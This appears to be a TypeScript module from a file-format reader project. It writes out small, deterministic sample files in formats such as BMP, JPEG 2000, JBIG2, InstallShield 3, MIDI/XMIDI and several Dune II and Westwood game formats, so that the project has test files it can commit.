/**
 * Sample files made from scratch: a small, valid file of each format that can
 * be made without the original tools, so there's something real to open and
 * test against that's ours to commit. `npm run samples` writes them to
 * samples/generated/; a test makes them again and checks the committed ones
 * still match, and that each reads as its format with nothing to warn about.
 *
 * Everything is worked out here, with nothing random, so the same bytes come
 * out every time. This runs in Node (the script, without a bundler, and the
 * tests), so it imports only the plain test encoders.
 */

import { emfPicture, emfPlusPicture, wmfPicture } from './metafiles.ts';
import { crc32 } from '../core/crc32.ts';
import { implode } from '../core/implode.test-util.ts';
import { packLzx, unpackSteps, type LzxStep } from '../core/lzx.test-util.ts';
import { packQuantum, type QuantumStep } from '../core/quantum.test-util.ts';
import { refPack } from '../core/refpack.test-util.ts';
import { dune2Compress, lcwLiterals, lcwRuns, lzw, rle } from '../formats/westwood/encoders.test-util.ts';
import { MIS } from '../formats/dune2000/mission-sniff.ts';
import { AT, BUILDING_SIZE, TEMPLATES_SIZE, UNIT_SIZE } from '../formats/dune2000/templates-layout.ts';
import { md5 } from '../core/md5.ts';
import { aesCbcEncrypt } from '../core/aes.ts';
import { lockNote } from '../formats/locknote.test-util.ts';
import { lockZipAes, lockZipCrypto } from '../formats/zip-crypt.test-util.ts';
import { dds, encodeBlocks, halve } from '../formats/dds.test-util.ts';
import { vorbisSetupPacket } from '../formats/ogg/setup.test-util.ts';
import * as biff from '../formats/cfb/excel.test-util.ts';
import { cell, formula, part as binaryPart, ptg, rec, shared, shares, w16, w32, w8, wf64, wide } from '../formats/ooxml/excel-binary.test-util.ts';
import { filePassOf, lockCryptoApi, lockPresentation, lockRc4, lockWord, lockWorkbook, lockXor, type OldLock } from '../formats/cfb/legacy-crypt.test-util.ts';
import { encryptAgile, encryptStandard } from '../formats/cfb/office-crypt.test-util.ts';
import { buildPdf, deflate, plainDocument, text as pdfText, updatePdf, type PdfObject } from '../formats/pdf/pdf.test-util.ts';

import * as jbig2 from '../formats/jbig2/encoders.test-util.ts';
import { box, encodeCodestream, jp2 } from '../formats/jpeg2000/encoder.test-util.ts';

export interface Sample {
    name: string;
    /** The format it must read as. */
    format: string;
    /** What it shows, for the samples' README. */
    about: string;
    data: Uint8Array;
    /** The warnings it's made to give (a document with macros warns that it has them); none unless it says. */
    warnings?: string[];
    /** The alerts it's made to give, the same way. */
    alerts?: string[];
}

const enc = new TextEncoder();
const u16 = (v: number) => [v & 0xff, (v >> 8) & 0xff];
const u32 = (v: number) => [...u16(v & 0xffff), ...u16(v >>> 16)];
const be32 = (v: number) => [v >>> 24, (v >> 16) & 0xff, (v >> 8) & 0xff, v & 0xff];
const u16be = (v: number) => [(v >> 8) & 0xff, v & 0xff];
const text = (s: string) => Array.from(enc.encode(s));
const bytes = (...parts: ArrayLike<number>[]) => Uint8Array.from(parts.flatMap((p) => Array.from(p)));
const hex = (v: number, digits: number) => (v >>> 0).toString(16).toUpperCase().padStart(digits, '0');

// Pictures

/**
 * A 320 × 200 test card in 16 colors: a band of each color across the top, a
 * checkerboard, a diagonal, and a frame round the edge. Small enough in 16
 * colors for the 4-bit formats, and plain enough to see at once if it's wrong.
 */
export function testCard(width = 320, height = 200): Uint8Array {
    const p = new Uint8Array(width * height);
    for (let y = 0; y < height; y++) {
        for (let x = 0; x < width; x++) {
            let v: number;
            if (x === 0 || y === 0 || x === width - 1 || y === height - 1) v = 15;
            else if (y < height / 4) v = Math.floor((x * 16) / width);
            else if (y < height / 2) v = ((x >> 3) + (y >> 3)) & 1 ? 7 : 8;
            else v = Math.abs(x - (y - height / 2) * 2) < 3 ? 14 : 1 + (((x >> 5) + (y >> 5)) % 6);
            p[y * width + x] = v;
        }
    }
    return p;
}

/** The test card in its EGA colors, as a JP2. */
function jpeg2000File(): Uint8Array {
    const [width, height] = [96, 60];
    const card = testCard(width, height);
    const colors = palette6();
    const components = [0, 1, 2].map((c) => Array.from(card, (v) => Math.round((colors[v * 3 + c] * 255) / 63)));
    // 300 points per inch: 11,811 per meter.
    const resolution = box('res ', box('resd', [...u16be(11811), ...u16be(1), ...u16be(11811), ...u16be(1), 0, 0]));
    const file = jp2(encodeCodestream(width, height, components, 2, 'Made by hand for .chimera'), width, height, 3, 16, resolution);
    return bytes(file, box('xml ', text('<?xml version="1.0"?>\n<title>A test card</title>\n')));
}

/** A page of one word and a drawing, as JBIG2. */
function jbig2File(): Uint8Array {
    const letters = [
        ['.####.', '##..##', '##....', '##....', '##....', '##..##', '.####.'],
        ['##..##', '##..##', '##..##', '######', '##..##', '##..##', '##..##'],
        ['######', '..##..', '..##..', '..##..', '..##..', '..##..', '######'],
        ['##...##', '###.###', '#######', '##.#.##', '##...##', '##...##', '##...##'],
    ];
    const wave = Array.from({ length: 16 }, (_, y) => Array.from({ length: 80 }, (_, x) => ((((x - 40) * (x - 40) + (y - 8) * (y - 8) * 9) >> 6) & 1 ? '#' : '.')).join(''));
    const line = jbig2.text([0, 1, 2, 3], [6, 6, 6, 7], 7, 8, 5, 2);
    return Uint8Array.from([
        ...jbig2.header(1),
        ...jbig2.segment(0, 0, 0, jbig2.symbols(letters)),
        ...jbig2.segment(1, 48, 1, jbig2.pageInfo(96, 40, 3937)),
        ...jbig2.segment(2, 6, 1, line, [0]),
        ...jbig2.segment(3, 38, 1, jbig2.generic(wave, 8, 18)),
        ...jbig2.segment(4, 49, 1, []),
        ...jbig2.segment(5, 51, 0, []),
    ]);
}

/** The 16 EGA colors, then a gray ramp, as a VGA palette: 6 bits a channel. */
export function palette6(): Uint8Array {
    const ega = [0x000000, 0x0000aa, 0x00aa00, 0x00aaaa, 0xaa0000, 0xaa00aa, 0xaa5500, 0xaaaaaa, 0x555555, 0x5555ff, 0x55ff55, 0x55ffff, 0xff5555, 0xff55ff, 0xffff55, 0xffffff];
    const p = new Uint8Array(768);
    for (let i = 0; i < 256; i++) {
        const rgb = i < 16 ? ega[i] : Math.round(((i - 16) * 255) / 239) * 0x010101;
        p.set(
            [(rgb >> 16) & 0xff, (rgb >> 8) & 0xff, rgb & 0xff].map((c) => c >> 2),
            i * 3
        );
    }
    return p;
}

/** A test pattern for bitmaps: the color of pixel (x, y), as RGB, the same whatever the bits a pixel. */
export function bitmapColor(bits: 4 | 8 | 24, x: number, y: number): [number, number, number] {
    if (bits === 24) return [x * 7, y * 20, (x * y) & 255];
    const index = bits === 4 ? (x + y) & 15 : (x + y * 3) & 255;
    const p = palette6();
    return [p[index * 3] << 2, p[index * 3 + 1] << 2, p[index * 3 + 2] << 2];
}

/**
 * A Windows bitmap (.bmp) of bitmapColor's pattern, 33 × 10 so each row needs padding: for 4 and 8 bits a pixel with
 * palette6's colors (16 of them, or all 256), bottom row first; for 24, top row first (a negative height). `pad` adds
 * the zeros some Windows programs write after the pixels to round the file to a multiple of 4.
 */
export function bitmap(bits: 4 | 8 | 24, { pad = false }: { pad?: boolean } = {}): Uint8Array {
    const [width, height] = [33, 10];
    const colors = bits === 24 ? 0 : 1 << bits;
    const stride = ((width * bits + 31) >> 5) * 4;
    const offset = 14 + 40 + colors * 4;
    const pixels = stride * height;
    const unpadded = offset + pixels;
    const length = pad ? (unpadded + 3) & ~3 : unpadded;
    const out = new Uint8Array(length);
    const v = new DataView(out.buffer);
    out.set([0x42, 0x4d]);
    v.setUint32(2, length, true);
    v.setUint32(10, offset, true);
    v.setUint32(14, 40, true);
    v.setInt32(18, width, true);
    v.setInt32(22, bits === 24 ? -height : height, true);
    v.setUint16(26, 1, true);
    v.setUint16(28, bits, true);
    v.setUint32(34, pixels, true);
    v.setInt32(38, 2835, true);
    v.setInt32(42, 2835, true);
    const p = palette6();
    for (let i = 0; i < colors; i++) out.set([p[i * 3 + 2] << 2, p[i * 3 + 1] << 2, p[i * 3] << 2, 0], 54 + i * 4);
    for (let y = 0; y < height; y++) {
        const row = offset + (bits === 24 ? y : height - 1 - y) * stride;
        for (let x = 0; x < width; x++) {
            if (bits === 24) {
                const [r, g, b] = bitmapColor(24, x, y);
                out.set([b, g, r], row + x * 3);
            } else if (bits === 8) out[row + x] = (x + y * 3) & 255;
            else out[row + (x >> 1)] |= ((x + y) & 15) << (x & 1 ? 0 : 4);
        }
    }
    return out;
}

/**
 * The test card as a run-length compressed bitmap (RLE8, or RLE4 two colors to a byte), with palette6's colors: runs of
 * one color as a count and the color, the rest as colors as they are (3 or more, padded to 2 bytes), an end-of-row
 * mark after each row but the last, and the end-of-picture mark.
 */
export function rleBitmap(bits: 4 | 8): Uint8Array {
    const [width, height] = [320, 200];
    const card = testCard(width, height);
    const stream: number[] = [];
    const literal = (pixels: number[]) => {
        const packed = bits === 8 ? pixels : Array.from({ length: Math.ceil(pixels.length / 2) }, (_, i) => (pixels[i * 2] << 4) | (pixels[i * 2 + 1] ?? 0));
        stream.push(0, pixels.length, ...packed, ...(packed.length & 1 ? [0] : []));
    };
    for (let y = height - 1; y >= 0; y--) {
        const row = Array.from(card.subarray(y * width, (y + 1) * width));
        const runAt = (i: number) => {
            let n = 1;
            while (i + n < width && n < 255 && row[i + n] === row[i]) n++;
            return n;
        };
        for (let x = 0; x < width;) {
            const run = runAt(x);
            if (run >= 3) {
                stream.push(run, bits === 8 ? row[x] : row[x] * 17);
                x += run;
                continue;
            }
            // Colors as they are, up to the next run of 3.
            let n = 0;
            while (x + n < width && n < 255 && runAt(x + n) < 3) n++;
            if (n >= 3) literal(row.slice(x, x + n));
            else for (let i = 0; i < n; i++) stream.push(1, bits === 8 ? row[x + i] : row[x + i] << 4);
            x += n;
        }
        if (y) stream.push(0, 0);
    }
    stream.push(0, 1);
    const colors = 1 << bits;
    const offset = 14 + 40 + colors * 4;
    const out = new Uint8Array(offset + stream.length);
    const v = new DataView(out.buffer);
    out.set([0x42, 0x4d]);
    v.setUint32(2, out.length, true);
    v.setUint32(10, offset, true);
    v.setUint32(14, 40, true);
    v.setInt32(18, width, true);
    v.setInt32(22, height, true);
    v.setUint16(26, 1, true);
    v.setUint16(28, bits, true);
    v.setUint32(30, bits === 8 ? 1 : 2, true);
    v.setUint32(34, stream.length, true);
    v.setInt32(38, 2835, true);
    v.setInt32(42, 2835, true);
    const p = palette6();
    for (let i = 0; i < colors; i++) out.set([p[i * 3 + 2] << 2, p[i * 3 + 1] << 2, p[i * 3] << 2, 0], 54 + i * 4);
    out.set(stream, offset);
    return out;
}

/**
 * An InstallShield 3 archive laid out as InstallShield's are: the 59-byte header, zeros to byte 255, each file's data
 * (imploded, or stored when `stored`), the directory table, the file table. Dates are 1997-02-25 11:51:24.
 */
export function installShieldZ(dirs: { name: string; files: { name: string; data: Uint8Array; stored?: boolean }[] }[]): Uint8Array {
    const DATE = 0x5e6c2259;
    const latin1 = (s: string) => Uint8Array.from(s, (c) => c.charCodeAt(0));
    const files = dirs.flatMap((d, dir) => d.files.map((f) => ({ ...f, dir, packed: f.stored ? f.data : implode(f.data) })));
    let at = 255;
    const placed = files.map((f) => ({ ...f, at: (at += f.packed.length) - f.packed.length }));
    const dirEntries = dirs.map((d) => {
        const name = latin1(d.name);
        const e = new Uint8Array(6 + name.length + 5);
        const v = new DataView(e.buffer);
        v.setUint16(0, d.files.length, true);
        v.setUint16(2, e.length, true);
        v.setUint16(4, name.length, true);
        e.set(name, 6);
        return e;
    });
    const fileEntries = placed.map((f) => {
        const name = latin1(f.name);
        const e = new Uint8Array(30 + name.length + 13);
        const v = new DataView(e.buffer);
        v.setUint16(1, f.dir, true);
        v.setUint32(3, f.data.length, true);
        v.setUint32(7, f.packed.length, true);
        v.setUint32(11, f.at, true);
        v.setUint32(15, DATE, true);
        v.setUint32(19, 0x20, true);
        v.setUint16(23, e.length, true);
        e[25] = f.stored ? 0x10 : 0;
        e[29] = name.length;
        e.set(name, 30);
        return e;
    });
    const dirsAt = at;
    const dirsSize = dirEntries.reduce((n, e) => n + e.length, 0);
    const filesSize = fileEntries.reduce((n, e) => n + e.length, 0);
    const out = new Uint8Array(dirsAt + dirsSize + filesSize);
    const v = new DataView(out.buffer);
    out.set([0x13, 0x5d, 0x65, 0x8c, 0x3a, 0x01, 0x02, 0x00]);
    v.setUint16(12, files.length, true);
    v.setUint32(14, DATE, true);
    v.setUint32(18, out.length, true);
    v.setUint32(
        22,
        files.reduce((n, f) => n + f.data.length, 0),
        true
    );
    v.setUint32(26, 0xff, true);
    v.setUint32(33, 255, true);
    v.setUint32(41, dirsAt, true);
    v.setUint32(45, dirsSize, true);
    v.setUint16(49, dirs.length, true);
    v.setUint32(51, dirsAt + dirsSize, true);
    v.setUint32(55, filesSize, true);
    for (const f of placed) out.set(f.packed, f.at);
    let p = dirsAt;
    for (const e of [...dirEntries, ...fileEntries]) {
        out.set(e, p);
        p += e.length;
    }
    return out;
}

/**
 * MPEG audio after an ID3v2.4 tag: the tag's 10-byte header (its flags saying a footer follows), `body` bytes of
 * frames left zero, the "3DI" footer; then two MPEG-1 layer III frames at 128 kbit/s and 44,100 Hz, stereo, each
 * 144 × 128,000 / 44,100 = 417 bytes of header and silence. `footer` sets the footer's first three bytes.
 */
export function mp3Tagged(body = 20, footer = '3DI'): Uint8Array {
    const size = [(body >> 21) & 0x7f, (body >> 14) & 0x7f, (body >> 7) & 0x7f, body & 0x7f];
    const frame = new Array<number>(417).fill(0);
    frame.splice(0, 4, 0xff, 0xfb, 0x90, 0x00);
    const tail = [...footer].map((c) => c.charCodeAt(0)).concat([4, 0, 0x10, ...size]);
    return Uint8Array.from([0x49, 0x44, 0x33, 4, 0, 0x10, ...size, ...new Array<number>(body).fill(0), ...tail, ...frame, ...frame]);
}

/**
 * An InstallShield 3 script (SETUP.INS) laid out as Counterstrike's are: B8 C9 0C 00, version 3.00.065, the sum of
 * every byte after it, Stirling's notice; how many labels; a size for each string variable (512 for the system's);
 * the system's string and number variables; the structures; the functions (each `dll` one in a DLL, else the
 * script's own, its parameters as [type, flags]); 0; the code given; and the compiler's version, its length last.
 */
export function installShieldScript({
    strings = ['SRCDIR', 'TARGETDIR'],
    own = [0xffff, 200],
    numbers = ['LAST_RESULT'],
    ownNumbers = 3,
    structures = [{ name: 'RECT', members: [[4, 4, 'left'] as [number, number, string]] }],
    functions = [{ params: [[4, 5]] as [number, number][] }, { dll: ['USER', 'ShowWindow'] as [string, string], returns: 6, params: [[7, 0]] as [number, number][] }],
    code = [0x2e, 0x00, 0x01, 0x00],
    compiler = '3.00.076',
}: {
    strings?: string[];
    own?: number[];
    numbers?: string[];
    ownNumbers?: number;
    structures?: { name: string; members: [number, number, string][] }[];
    functions?: { dll?: [string, string]; returns?: number; params: [number, number][] }[];
    code?: number[];
    compiler?: string;
} = {}): Uint8Array {
    const bytes: number[] = [0xb8, 0xc9, 0x0c, 0x00, 0x16, 0x00, 0x34, 0x12, 0, 0, 0, 0];
    const u16 = (...vs: number[]) => vs.forEach((v) => bytes.push(v & 255, v >> 8));
    const text = (s: string) => bytes.push(...Array.from(s, (c) => c.charCodeAt(0)));
    const name = (s: string) => {
        u16(s.length);
        text(s);
    };
    const notice = '\r\nStirling Technologies, Inc.  (c) 1990-1994\r\n\r\n';
    bytes.push(notice.length);
    text(notice);
    u16(10, strings.length + own.length, ...strings.map(() => 0x200), ...own, strings.length);
    strings.forEach((s, i) => {
        u16(i);
        name(s);
    });
    u16(numbers.length + ownNumbers, numbers.length);
    numbers.forEach((s, i) => {
        u16(i);
        name(s);
    });
    u16(structures.length);
    for (const s of structures) {
        u16(0);
        name(s.name);
        u16(s.members.length);
        for (const [type, size, member] of s.members) {
            u16(type, size);
            name(member);
        }
    }
    u16(functions.length);
    for (const f of functions) {
        if (f.dll) {
            u16(1, f.returns ?? 4);
            name(f.dll[0]);
            name(f.dll[1]);
        } else u16(2, 0, 0, 0);
        u16(f.params.length, ...f.params.flat());
    }
    u16(0);
    bytes.push(...code);
    text(compiler);
    bytes.push(compiler.length);
    const sum = bytes.slice(12).reduce((n, v) => n + v, 0);
    bytes.splice(8, 4, sum & 255, (sum >> 8) & 255, (sum >> 16) & 255, sum >>> 24);
    return Uint8Array.from(bytes);
}

/**
 * InstallShield 3's setup files (_INST32I.EX_) laid out as Counterstrike's are: 2A AB 79 D8 00 01 00 00, the
 * copyright cut off at 70 bytes, how many files, 0; each file's entry (where its data is, its sizes, 8 zeros, its two
 * names), then each file's data, imploded, one after another.
 */
export function installShieldEngine(files: { name: string; alias: string; data: Uint8Array }[]): Uint8Array {
    const latin1 = (s: string) => Array.from(s, (c) => c.charCodeAt(0));
    const packed = files.map((f) => implode(f.data));
    const header = [0x2a, 0xab, 0x79, 0xd8, 0, 1, 0, 0, ...latin1('Copyright (c) 1990-1995 Stirling Technologies, Inc. All Rights Reserve'), files.length, 0, 0, 0];
    let at = header.length + files.reduce((n, f) => n + 24 + f.name.length + f.alias.length, 0);
    const u16 = (v: number) => [v & 255, v >> 8];
    const u32 = (v: number) => [v & 255, (v >> 8) & 255, (v >> 16) & 255, v >>> 24];
    const entries = files.flatMap((f, i) => {
        const e = [...u32(at), ...u32(packed[i].length), ...u32(f.data.length), 0, 0, 0, 0, 0, 0, 0, 0, ...u16(f.name.length), ...latin1(f.name), ...u16(f.alias.length), ...latin1(f.alias)];
        at += packed[i].length;
        return e;
    });
    const out = new Uint8Array(at);
    out.set([...header, ...entries]);
    let p = header.length + entries.length;
    for (const d of packed) {
        out.set(d, p);
        p += d.length;
    }
    return out;
}

/**
 * An InstallShield 3 package list (SETUP.PKG) laid out as Counterstrike's three are: 4A A3, where the list of archives
 * are, 2; a block for each archive (its length, its groups, its files, each name followed by a zero); then each disk's
 * list (0, the disk, how many): on disk 1 the archives (each its name, 1 and 1, where its block starts), and on each
 * disk the files `copied` as they are (each its name, 2 and 0, its size).
 */
export function installShieldPkg(
    archives: { name: string; groups: { name: string; files: { name: string; size: number }[] }[] }[],
    copied: { name: string; size: number; disk: number }[] = []
): Uint8Array {
    const bytes: number[] = [0x4a, 0xa3, 0, 0, 0, 0, 2, 0, 0, 0];
    const u16 = (v: number) => bytes.push(v & 255, v >> 8);
    const u32 = (v: number) => bytes.push(v & 255, (v >> 8) & 255, (v >> 16) & 255, v >>> 24);
    const latin1 = (s: string) => bytes.push(...Array.from(s, (c) => c.charCodeAt(0)));
    const blocks = archives.map((a) => {
        const at = bytes.length;
        u32(0);
        u16(a.groups.length);
        for (const g of a.groups) {
            u16(g.name.length);
            latin1(g.name);
            bytes.push(0);
        }
        u16(a.groups.reduce((n, g) => n + g.files.length, 0));
        a.groups.forEach((g, i) =>
            g.files.forEach((f) => {
                u16(i);
                u32(f.size);
                bytes.push(f.name.length);
                latin1(f.name);
                bytes.push(0);
            })
        );
        const length = bytes.length - at - 4;
        bytes.splice(at, 4, length & 255, (length >> 8) & 255, (length >> 16) & 255, length >>> 24);
        return at;
    });
    const listAt = bytes.length;
    bytes.splice(2, 4, listAt & 255, (listAt >> 8) & 255, (listAt >> 16) & 255, listAt >>> 24);
    const disks = Math.max(1, ...copied.map((f) => f.disk));
    for (let disk = 1; disk <= disks; disk++) {
        const here = copied.filter((f) => f.disk === disk);
        u16(0);
        u16(disk);
        u16((disk === 1 ? archives.length : 0) + here.length);
        if (disk === 1)
            archives.forEach((a, i) => {
                u16(a.name.length);
                latin1(a.name);
                bytes.push(1, 1);
                u32(blocks[i]);
            });
        for (const f of here) {
            u16(f.name.length);
            latin1(f.name);
            bytes.push(2, 0);
            u32(f.size);
        }
    }
    return Uint8Array.from(bytes);
}

/**
 * A Miles AIL 2 digital sound driver as Miles laid them out (DMASOUND.ASM): where the function table is, the copyright
 * ending in 0x1A, the table (ending 0xFFFF), the description table and its device names, then the code: here each
 * function is a bare far return (0xCB), so nothing would happen if one were called.
 */
export function ailDriver(): Uint8Array {
    const copyright = text('Copyright (C) 2026 Chimera sample, not a real driver.\x1a');
    const functions = [100, 101, 102, 104, 123, 124, 125, 126];
    const table = 2 + copyright.length;
    const description = table + functions.length * 4 + 2;
    const names = text('Sample Sound Card\0Its Twin\0\0');
    const code = description + 24 + names.length;
    return bytes(
        u16(table),
        copyright,
        ...functions.map((f, i) => [...u16(f), ...u16(code + i)]),
        u16(0xffff),
        // Needs AIL 2.00; type 2 (digital); plays VOC files; the names; port 0x220, IRQ 7, DMA 1, no DRQ; no timer; no display.
        u16(200),
        u16(2),
        text('VOC\0'),
        u16(description + 24),
        u16(0),
        u16(0x220),
        u16(7),
        u16(1),
        u16(0xffff),
        u16(0xffff),
        u16(0),
        names,
        functions.map(() => 0xcb)
    );
}

/**
 * Westwood AdLib music (.adl) as Dune II's are laid out (version 3): the track table, where each program and instrument is
 * (counting from the end of the track table), then the data. Track 0 starts the conductor (voice 9), which sets the tempo
 * and starts programs 1 and 2. Program 1, on voice 0, loops two notes with a count of 0xBB, as Westwood's tools do (the
 * repeat lands on the count, which as a command does nothing). Program 2, on voice 1, plays a note, jumps to the next
 * command, rests and stops. Then two instruments. `version` picks the tables' sizes; `change` alters the data before the
 * offsets are worked out.
 */
export function adlMusic({ version = 3, count = 0xbb, change }: { version?: 1 | 3 | 4; count?: number; change?: (programs: number[][]) => void } = {}): Uint8Array {
    const slots = version === 1 ? 150 : version === 4 ? 500 : 250;
    const programs = [
        // Voice 9, priority 0x10: tempo 0x40, start programs 1 and 2, stop.
        [9, 0x10, 0xa6, 0x40, 0x82, 1, 0x82, 2, 0x88],
        // Voice 0, priority 0x20: instrument 0, repeat count, two notes, repeat back to the count (8 back from after itself), stop.
        [0, 0x20, 0x90, 0, 0x80, count, 0x45, 0x10, 0x47, 0x10, 0x81, ...u16(-8 & 0xffff), 0x88],
        // Voice 1, priority 0x20: instrument 1, a note, a jump to the next command, a rest, stop.
        [1, 0x20, 0x90, 1, 0x30, 0x20, 0x84, 0, 0, 0x89, 0x10, 0x88],
    ];
    change?.(programs);
    // A soft organ and a bright bell, register by register (0x20, 0x23, 0xC0, 0xE0, 0xE3, 0x40, 0x43, 0x60, 0x63, 0x80, 0x83).
    const instruments = [
        [0x21, 0x21, 0x0e, 0, 0, 0x1a, 0x00, 0xf1, 0xf1, 0x55, 0x55],
        [0x07, 0x12, 0x01, 0, 0, 0x4f, 0x00, 0xf2, 0xf2, 0x60, 0x72],
    ];
    const tracks = version === 4 ? [...u16(0), ...new Array(498).fill(0xff)] : [0, ...new Array(119).fill(0xff)];
    const table = new Array(slots * 4).fill(0xff);
    let at = slots * 4;
    const body: number[] = [];
    const place = (list: number[][], from: number) =>
        list.forEach((item, i) => {
            table.splice((from + i) * 2, 2, ...u16(at));
            body.push(...item);
            at += item.length;
        });
    place(programs, 0);
    place(instruments, slots);
    return bytes(tracks, table, body);
}

/**
 * Dune II's DUNE.CFG as SETUP.EXE writes it: graphics 12; music on the MT-32 (6), effects through Westwood's AdLib player
 * (1), voices on a Sound Blaster Pro (2); the mouse and extended memory on; German. Each of the first 8 stored as
 * (value + n) XOR 0xA5, n from 7 down; the language as it is; then the checksum.
 */
export function duneCfg(values = [12, 6, 1, 2, 1, 1, 0, 0], language = 2): Uint8Array {
    const sum = values.reduce((s, v) => s + v, 0) & 0xff;
    return Uint8Array.from([...values.map((v, i) => ((v + 7 - i) & 0xff) ^ 0xa5), language, sum ^ 0xa5]);
}

/** Dune II's OPTIONS.CFG with the game's defaults: music and sounds on, normal speed, hints on, auto-scroll off. */
export function duneOptions(values = [1, 1, 2, 1, 0]): Uint8Array {
    return bytes(...values.map(u16));
}

/**
 * A Dune II script (EMC) in the game's own style, for the computer's teams: a subroutine at word 0 (wait 30 ticks,
 * return), then Normal's loop at 4, which calls it ("push where to come back to", then a jump), compares the team's
 * members with 5, and switches back to the team's first script; Flee's, at 14, returns at once. The FORM's size counts the
 * whole file, as Westwood's compiler wrote it. `change` alters the instructions before they're written.
 */
export function emcScript({ entries = [4, 4, 14, 4, 4], change }: { entries?: number[]; change?: (words: number[]) => void } = {}): Uint8Array {
    // prettier-ignore
    const code = [
        0x4300 | 30, 0x4e00, 0x4c01, 0x4801, // push 30, call routine 0 (wait), drop 1, return from a call
        0x4201, 0x8000, // push where to come back to, jump to 0
        0x4e02, 0x4200, 0x4405, 0x5104, 0x2f00, 0x8004, // call routine 2 (members), push the result, push 5, <, jump to 4 if zero
        0x4e09, 0x8004, // call routine 9 (back to the first script), jump to 4
        0x4801, // Flee: return from a call
    ];
    change?.(code);
    const be16 = (v: number) => [(v >> 8) & 0xff, v & 0xff];
    const chunk = (id: string, words: number[]) => [...text(id), ...be32(words.length * 2), ...words.flatMap(be16)];
    const body = [...text('EMC2'), ...chunk('ORDR', entries), ...chunk('DATA', code)];
    return bytes(text('FORM'), be32(8 + body.length), body);
}

/** A note for xmidiMusic: when it starts and how long it lasts, in the player's 120ths of a second, on which channel. */
export interface XmidiNote {
    time: number;
    channel: number;
    note: number;
    velocity: number;
    length: number;
}

/** The notes of xmidiMusic's two sequences: a phrase on channel 1 with a pause of 300 ticks, and a chord on channel 2. */
export const XMIDI_NOTES: XmidiNote[][] = [
    [
        { time: 0, channel: 0, note: 60, velocity: 100, length: 60 },
        { time: 60, channel: 0, note: 64, velocity: 90, length: 60 },
        { time: 420, channel: 0, note: 67, velocity: 80, length: 240 },
    ],
    [
        { time: 10, channel: 1, note: 48, velocity: 70, length: 120 },
        { time: 10, channel: 1, note: 52, velocity: 70, length: 120 },
        { time: 10, channel: 1, note: 55, velocity: 70, length: 200 },
    ],
];

/** Where xmidiMusic's loop ends, in ticks: after the first sequence's last note (420 + 240). */
export const LOOP_END = 700;

/**
 * XMIDI music as Miles's MIDIFORM wrote it: FORM XDIR with INFO (2 sequences, little-endian), then CAT XMID with a FORM
 * XMID for each. The first has a TIMB chunk (one instrument, patch 5 of bank 1), a program change, a tempo event, and
 * XMIDI_NOTES[0]; the second an RBRN chunk (branch 0 at its first note) and XMIDI_NOTES[1]. Times are interval bytes below
 * 0x80, added up; each note-on carries its length; there are no note-offs. With `loop`, the first sequence's notes are
 * wrapped in a FOR (controller 116, the count given) at time 0 and a NEXT (117, the value given) at LOOP_END; `loops` nests
 * that many FORs (each count 1) around them.
 */
export function xmidiMusic({ loop, loops = 1 }: { loop?: [count: number, next: number]; loops?: number } = {}): Uint8Array {
    const vlq = (v: number) => {
        const out = [v & 0x7f];
        for (v >>= 7; v > 0; v >>= 7) out.unshift((v & 0x7f) | 0x80);
        return out;
    };
    const intervals = (ticks: number) => {
        const out: number[] = [];
        for (; ticks > 127; ticks -= 127) out.push(127);
        if (ticks) out.push(ticks);
        return out;
    };
    const chunk = (id: string, body: number[]) => [...text(id), ...be32(body.length), ...body, ...(body.length & 1 ? [0] : [])];
    const events = (notes: XmidiNote[], before: number[], wrap?: [number, number]) => {
        const out = [...before];
        if (wrap) for (let k = 0; k < loops; k++) out.push(0xb0, 116, k === loops - 1 ? wrap[0] : 1);
        let now = 0;
        for (const n of notes) {
            out.push(...intervals(n.time - now), 0x90 | n.channel, n.note, n.velocity, ...vlq(n.length));
            now = n.time;
        }
        if (wrap) {
            out.push(...intervals(LOOP_END - now));
            now = LOOP_END;
            for (let k = 0; k < loops; k++) out.push(0xb0, 117, k === 0 ? wrap[1] : 127);
        }
        return [...out, 0xff, 0x2f, 0x00];
    };
    const form0 = [
        ...text('XMID'),
        ...chunk('TIMB', [...u16(1), 5, 1]),
        // Program 5 on channel 1, and a tempo event (which the player ignores) of 400,000 µs a beat.
        ...chunk('EVNT', events(XMIDI_NOTES[0], [0xc0, 5, 0xff, 0x51, 0x03, 0x06, 0x1a, 0x80], loop)),
    ];
    const form1 = [...text('XMID'), ...chunk('RBRN', [...u16(1), ...u16(0), ...u32(1)]), ...chunk('EVNT', events(XMIDI_NOTES[1], []))];
    const cat = [...text('XMID'), ...[form0, form1].flatMap((f) => [...text('FORM'), ...be32(f.length), ...f])];
    return bytes(chunk('FORM', [...text('XDIR'), ...chunk('INFO', u16(2))]), text('CAT '), be32(cat.length), cat);
}

/**
 * A standard MIDI file, format 1 at 480 ticks a beat: track 1 the tempo (500,000 µs a beat, then 250,000 from tick 480),
 * track 2 named "Melody", program 40 on channel 1, a note from 0 to 480 and one from 960 to 1440, the second pair written
 * with running status (and a velocity-0 note-on for its note-off), and a system-exclusive message.
 */
export function standardMidi(): Uint8Array {
    const track = (events: number[]) => [...text('MTrk'), ...be32(events.length), ...events];
    // A delay of 480 is 0x83 0x60 as a variable-length number.
    const tempo = track([0x00, 0xff, 0x51, 0x03, 0x07, 0xa1, 0x20, 0x83, 0x60, 0xff, 0x51, 0x03, 0x03, 0xd0, 0x90, 0x00, 0xff, 0x2f, 0x00]);
    const melody = track([
        ...[0x00, 0xff, 0x03, 0x06, ...text('Melody')],
        ...[0x00, 0xc0, 40],
        ...[0x00, 0xf0, 0x03, 0x41, 0x10, 0xf7],
        ...[0x00, 0x90, 60, 100],
        ...[0x83, 0x60, 0x80, 60, 64],
        ...[0x83, 0x60, 0x90, 64, 90],
        ...[0x83, 0x60, 64, 0],
        ...[0x00, 0xff, 0x2f, 0x00],
    ]);
    return bytes(text('MThd'), be32(6), [0, 1, 0, 2, 0x01, 0xe0], tempo, melody);
}

/**
 * A remap like Dune II's GRAYRMAP.TBL, for that palette: color 0 (see-through) and the grays stay as they are, and each
 * EGA color becomes the gray of its brightness.
 */
export function grayRemap(): Uint8Array {
    const p = palette6();
    return Uint8Array.from({ length: 256 }, (_, i) => {
        if (i === 0 || i >= 16) return i;
        const light = 0.3 * p[i * 3] + 0.59 * p[i * 3 + 1] + 0.11 * p[i * 3 + 2];
        return 16 + Math.round((light / 63) * 239);
    });
}

/** CPS: the file size, the compression, the decoded size, the palette size, the palette, the picture. */
function cps(compression: number, body: ArrayLike<number>, { size = 64000, pal = palette6() as ArrayLike<number> } = {}): Uint8Array {
    const rest = [...u16(compression), ...u32(size), ...u16(pal.length), ...Array.from(pal), ...Array.from(body)];
    return bytes(u16(rest.length), rest);
}

